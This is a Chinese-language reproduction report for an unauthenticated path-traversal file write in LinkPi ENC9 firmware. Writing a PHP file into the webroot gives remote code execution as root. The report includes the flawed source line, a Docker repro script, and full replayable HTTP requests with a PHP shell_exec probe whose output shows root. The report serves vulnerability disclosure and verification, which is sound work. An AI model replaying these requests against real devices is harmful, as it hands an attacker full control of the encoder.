# VULN-uploadres-traversal-rce —— LinkPi ENC9 20260930 `/link/upd/uploadRes.php` 未认证路径穿越任意文件写（写 webroot 得 root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC9（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:a572156534f3592c827fc088c307444e556412af618bf33ae65fdb1bca201386`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点）
- 漏洞组件：`/link/webflex/link/upd/uploadRes.php`（无 `session.php`、无任何认证）
- 根因：分片上传处理器直接用 POST 的 `fileName` 拼目标路径且不做任何过滤 / 规范化：
  `$finalFile = "/link/res/".$_POST['fileName'];`（第 40 行），随后 `fopen($finalFile,"c+b")` +
  `stream_copy_to_stream(...)` 写入任意内容，只在最后一片做 md5 自洽校验（`fileMd5` 由攻击者自带，
  不构成鉴权）。php-fpm 以 `-R`（root）运行，写 `/link/webflex/*.php` 即成为 root 可执行代码。
- 触发：未认证 multipart `POST /link/upd/uploadRes.php`，字段
  `chunkCount=1&chunkIndex=0&chunkSize=<n>&fileSize=<n>&fileMd5=<md5>`、
  `fileName=../webflex/lp_uploadres_probe.php`、`fileBlob=<php 内容>`
  （`/link/res/../webflex/...` = `/link/webflex/...`）
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：上传前 `GET /lp_uploadres_probe.php` → **404**
  - 触发：上传返回 `{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php",...}`
  - 读回：`GET /lp_uploadres_probe.php` → **200**，`VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)`，
    并回显 `REMOTE=192.168.65.1`（非回环客户端地址）
- 证据：`evidence/VULN-uploadres-traversal-rce.pcap`（50 帧）、`poc/VULN-uploadres-traversal-rce.py`、本报告
- 估计严重度：CWE-22（路径穿越）/ CWE-434（危险类型文件上传）→ CWE-78，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**（写入 webroot 后 PHP 以 root 执行）

## 2. 前置条件与边界

- 需要的配置：无（`service.json` php/nginx 默认开启，`/link/update`、`/link/res` 存在可写）。
- 触发条件：访问 Web 端口 80；`uploadRes.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 不依赖会话、不依赖 `/link/res/` 是否可列为目录（使用固定 `../webflex/` 相对路径）。
- 不覆盖：同一目录下 `uploadConf.php`（另列 `VULN-uploadconf-tzselect-rce`）、`uploadStorage.php`
  （只能写 `/root/usb`，且拒绝 `..`，影响较低，未单独出条目）、`uploadPatch.php`（另说，见边界）。
- 未测：向 `/var/spool/cron/crontabs/root` 写 cron 的持久化路径（容器内 crond 未启动）、写入其他目录的副作用。

## 3. 复现环境

- 固件/镜像（ENC9 20260930）：
  - 固件 zip sha256 `362cfdb2ad10af2eacaa325f30bf19c2be4646ba7dccc25f3231bb6288825379`；
    `rootfs.img` sha256 `da42a896ea42d559af26af657b9f21b8cfc424b584b3d6ed11f3da002357bb36`
  - 镜像 `linkpi-enc9:20260930`，digest `sha256:a572156534f3592c827fc088c307444e556412af618bf33ae65fdb1bca201386`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 源码要点：`uploadRes.php` 第 40 行 `$finalFile = "/link/res/".$_POST['fileName'];`，第 66 行
  `$out = fopen($finalFile, "c+b");`，第 89–94 行 md5 比对（`fileMd5` 由客户端提交）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc9_20260930 <image>
PORT=$(docker port linkpi_enc9_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadres-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadres-traversal-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 4 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /lp_uploadres_probe.php` | 404（对照） |
| 3 | `POST /link/upd/uploadRes.php`（multipart，`fileName=../webflex/lp_uploadres_probe.php`） | 200 `{"success":true,...}` |
| 4 | `GET /lp_uploadres_probe.php` | 200 `VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1` |

上传的 PHP 内容（PoC 内置）：
`<?php echo 'VULNPROBE ' . shell_exec('id') . ' REMOTE=' . $_SERVER['REMOTE_ADDR']; ?>`

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0520dfcea29f699d320442bb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=ae9db091be12f61e2c608ae4b3791c59; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /lp_uploadres_probe.php` → 404

```http
GET /lp_uploadres_probe.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0520dfcea29f699d320442bb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadRes.php`，`fileName=../webflex/lp_uploadres_probe.php`（multipart，写 PHP 到 webroot）

```http
POST /link/upd/uploadRes.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 953
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulnef36c2f90ca844b395a499d2917f7fcd
X-Repro-Nonce: RV-0520dfcea29f699d320442bb
Connection: close

------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="chunkCount"

1
------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="chunkIndex"

0
------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="chunkSize"

85
------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="fileSize"

85
------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="fileMd5"

ebbb07a47c73ead9e99ebf08431d2689
------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="fileName"

../webflex/lp_uploadres_probe.php
------vulnef36c2f90ca844b395a499d2917f7fcd
Content-Disposition: form-data; name="fileBlob"; filename="lp_uploadres_probe.php"
Content-Type: application/x-php

<?php echo 'VULNPROBE ' . shell_exec('id') . ' REMOTE=' . $_SERVER['REMOTE_ADDR']; ?>
------vulnef36c2f90ca844b395a499d2917f7fcd--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php","md5":"ebbb07a47c73ead9e99ebf08431d2689"}
```

### 第 4 步：读回：`GET /lp_uploadres_probe.php` → 200，`VULNPROBE uid=0(root) … REMOTE=…`

```http
GET /lp_uploadres_probe.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0520dfcea29f699d320442bb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)
 REMOTE=192.168.65.1
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-uploadres-traversal-rce.pcap`：**50 帧**；sha256 `9e1cbcb51f5fc5bf6d7dafe5a239b4ea7a3493e310c7e84f3f45f992a8ea3e08`
- nonce：`RV-0520dfcea29f699d320442bb`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **4** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57315`（宿主发布端口）
- 逐帧（`tshark` 复核；4 个 HTTP 请求、4 条 TCP 会话、共 50 帧）：
  - 帧 5 `GET /dashboard.php` → 帧 7（`302`）
  - 帧 17 `GET /lp_uploadres_probe.php` → 帧 19（`404`）
  - 帧 30 `POST /link/upd/uploadRes.php` → 帧 33（`200`）
  - 帧 43 `GET /lp_uploadres_probe.php` → 帧 45（`200`）

### 5.2 关键响应

- 上传响应（PCAP 第 33 帧）：
  `{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php","md5":"ebbb07a47c73ead9e99ebf08431d2689"}`
- 读回响应（PCAP 第 45 帧）：`VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1`
  —— 证明写入的 PHP 被 nginx → php-fpm 以 root 执行，且客户端地址为非回环的 192.168.65.1

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 上传前 `GET /lp_uploadres_probe.php` | 404 | 404 |
| 触发 | 未认证上传 `fileName=../webflex/...php` | 200 success | 200 `success:true` |
| 读回 | `GET /lp_uploadres_probe.php` | 200 含 root id | 200 `uid=0(root) ... REMOTE=192.168.65.1` |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 `uploadStorage.php` / `uploadPatch.php`（后者在 `exec("tar xf ... link/config/hardware.json allow.json -C /tmp/")`，
  文件名由代码固定且用 `escapeshellarg`；未发现同等可直接利用的注入；未深入）。
- 未测 cron 持久化（容器未跑 crond）与设备重启后的变化。
- 本轮 ENC9 的 PCAP 一次含全部 4 个响应（50 帧，nonce `RV-0520dfcea29f699d320442bb`）；
  PoC 末尾保留 0.5s 等待以避免退出瞬间截断抓包。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发）；容器侧来源由被写入的 PHP 回显
  `REMOTE_ADDR=192.168.65.1` 证明。
- 该漏洞是本轮审计发现，与已交付的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/upd/uploadRes.php`（20260930 rootfs 原始文件）
